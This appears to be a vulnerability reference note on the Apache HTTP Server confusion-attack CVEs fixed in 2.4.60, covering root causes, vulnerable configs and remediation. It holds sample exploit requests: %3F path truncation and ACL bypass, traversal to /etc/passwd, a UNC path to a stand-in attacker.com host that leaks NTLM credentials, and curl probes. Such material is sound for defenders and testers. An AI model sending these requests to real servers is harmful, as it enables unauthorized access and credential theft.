# Apache HTTP Server Confusion Attacks (CVE-2024-38472 through CVE-2024-38477)

**CVEs:** CVE-2024-38472, CVE-2024-39573, CVE-2024-38477, CVE-2024-38476, CVE-2024-38475, CVE-2024-38474, CVE-2024-38473, CVE-2023-38709
**Fixed in:** Apache HTTP Server 2.4.60 (2024-07-01)
**Severity:** P1 — RCE via gadget chaining, ACL bypass

## Overview

Apache processes requests through hundreds of modules sharing `request_rec` structure. Modules modify fields without understanding each other's semantics → three categories of Confusion Attacks.

## Indicators of Vulnerability

- Apache HTTP Server < 2.4.60 with `mod_rewrite` enabled
- `RewriteRule` directives mapping URL paths to filesystem paths (e.g., `/var/user/$1`)
- `<Location>` ACL blocks combined with `RewriteRule` path rewriting
- `AddHandler` directives associating file extensions with script handlers (PHP, CGI)
- Windows hosts running Apache (UNC path SSRF via CVE-2024-38472)
- `mod_include`, `mod_cgi`, or `mod_proxy` enabled alongside `mod_rewrite`

## Attack 1: Filename Confusion

### Root Cause

`mod_rewrite` treats `r->filename` as URL during rewriting (calling `splitout_queryargs()`) even when target is filesystem path. `%3F` (encoded `?`) truncates paths.

### Primitive 1-1: Path Truncation via `%3F`

**Vulnerable config:**
```apache
RewriteEngine On
RewriteRule "^/user/(.+)$" "/var/user/$1/profile.yml"
```

**Exploit:**
```
GET /user/orange%3F HTTP/1.1
# r->filename becomes /var/user/orange (truncates /profile.yml)
# Serves the orange directory instead of profile.yml
```

### Primitive 1-2: ACL Bypass via `%3F`

**Vulnerable config:**
```apache
<Location "/admin">
    Require all denied
</Location>
RewriteRule "^/user/(.+)$" "/admin/$1"
```

**Exploit:**
```
GET /user/orange%3Fadmin HTTP/1.1
# RewriteRule matches, then %3F (?admin) truncates to /admin — ACL bypass
```

## Attack 2: DocumentRoot Confusion

`r->filename` can point outside DocumentRoot via RewriteRules using filesystem paths → traverse to serve source or invoke local gadgets.

### Primitive 2-1: Server-Side Source Code Disclosure

```
GET /view?page=../../../../etc/passwd HTTP/1.1
# Via path traversal in RewriteRule backreference
```

### Primitive 2-2: Local Gadgets (XSS, LFI, SSRF, RCE)

Internal handlers accessible via filenames (`/server-status`, `/cgi-bin/printenv.pl`, error pages). Manipulate `r->filename` via DocumentRoot confusion:

- **XSS gadget**: `/error/include/top.html` → reflected XSS
- **LFI gadget**: `mod_include` SSI files → file read
- **SSRF gadget**: `mod_proxy` configured handlers → internal SSRF
- **RCE gadget**: CGI scripts with user-controlled arguments

### Primitive 2-3: Jailbreak from Local Gadgets

Chain local gadget → Redmine RCE: trigger `r->filename` to point to Redmine's internal Ruby files, leverage `mod_passenger` to interpret as application code.

## Attack 3: Handler Confusion

### Primitive 3-1: Overwrite Handler

`r->handler` controls how Apache processes `r->filename`. If attacker overwrites `r->handler` via `.htaccess` or misconfigured `AddHandler`:

```apache
AddHandler application/x-httpd-php .html
# All .html files now executed as PHP
```

**Via upload + handler manipulation:**
1. Upload file with `.html` extension containing PHP
2. Trigger `AddHandler` to execute as PHP → RCE

### Primitive 3-2: Invoke Arbitrary Handlers

**Windows UNC SSRF (CVE-2024-38472):**
```
GET /path HTTP/1.1
# mod_rewrite sets r->filename = \\attacker.com\share\file
# Windows follows UNC path, leaks NTLM credential or triggers SSRF
```

**Proxy encoding bypass (CVE-2024-39573, CVE-2024-38473):**
```
GET /proxy/http://internal-service/secret HTTP/1.1
X-Forwarded-For: 127.0.0.1
# Handler confusion causes proxy handler to invoke internal request
```

## Detection and Testing

```bash
# Test path truncation — %3F truncates r->filename at the ? boundary
curl "https://target.example.com/user/test%3Ffile"
curl "https://target.example.com/user/test%3F../admin"

# Test handler confusion (if .htaccess writable)
# Upload file, test AddHandler directives

# Test DocumentRoot escape via backreference traversal
curl "https://target.example.com/path%3F../../../../etc/passwd"

# Check Apache version — anything below 2.4.60 is potentially vulnerable
curl -I https://target.example.com | grep Server
```

## Validation and Impact

Confirm by chaining primitives:

1. **ACL bypass**: `GET /user/test%3Fadmin` → 200 from `Require all denied` location
2. **Source disclosure**: raw source of server-side script instead of executed output
3. **RCE via gadget chain**: CGI execution with attacker-controlled args via DocumentRoot confusion

Impact tiers:
- Filename confusion → access control bypass
- DocumentRoot confusion → source code disclosure
- SSRF via Windows UNC paths (CVE-2024-38472) → credential relay
- Handler confusion → RCE via local gadget chaining
- XSS escalation to RCE via `mod_include`

## Key Takeaways

- Root cause is **architectural**: `request_rec` shared across modules that don't validate each other's semantics
- `%3F` in URL path truncates `RewriteRule` filesystem target, bypassing path-matching ACLs
- Local gadgets (`/cgi-bin/printenv.pl`, error pages) reachable via DocumentRoot confusion → chain to RCE
- Upgrade to Apache HTTP Server 2.4.60+; audit all `RewriteRule` directives referencing filesystem paths
- Restrict `AllowOverride` to minimum to prevent `.htaccess`-based handler manipulation
